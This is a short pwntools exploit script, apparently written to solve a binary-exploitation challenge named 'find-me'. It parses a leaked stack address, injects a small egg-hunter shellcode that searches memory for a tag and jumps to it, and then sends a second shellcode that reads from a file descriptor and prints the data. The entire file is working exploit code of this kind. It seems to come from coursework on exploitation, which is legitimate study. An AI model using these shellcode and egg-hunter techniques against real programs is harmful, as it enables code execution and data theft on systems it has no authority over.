from pwn import *

host = "6447.lol"
port = "3001"
local = "./find-me"

p = process(local)
# p = remote(host, port)
context.arch = "amd64"

p.recvuntil(b'new stack ')
ext = p.recvline().strip()
leak = int(ext, 16)
log.info(f'{hex(leak)}')

tags = b'lxxllxxl'
tag = u64(tags)
log.info(f'{hex(tag)}')

# shellcode1 = asm(f"""
# 								 mov r10, {leak}
# 								 mov r11d, {tag & 0xffffffff}

# 								 .loop:
# 								 cmp [r10], r11d
# 								 je .win
# 								 add r10, 4
# 								 jmp .loop
								 
# 								 .win:
# 								 jmp r10
# """)

shellcode1 = asm(f"""
    movabs rdi, {leak}              
    movabs rax, {tag}               
    cld                          
.loop:
    scasq                        
    jne .loop                    
    jmp rdi                    
""")

print(f"Shellcode length: {len(shellcode1)} bytes")
p.sendlineafter(b"smallbuf shellcode", shellcode1)

shellcode2 = asm(f"""
									mov rax, 0
									mov rdi, 1000
									sub rsp, 100
									mov rsi, rsp
									mov rdx, 100
									syscall
										
									mov rdx, rax
									mov rdi, 1
									mov rsi, rsp
									mov rax, 1
									syscall
""")

print(f"Shellcode length: {len(shellcode2)} bytes")

p.sendlineafter(b"bigbuf shellcode:", tags + shellcode2)

p.interactive()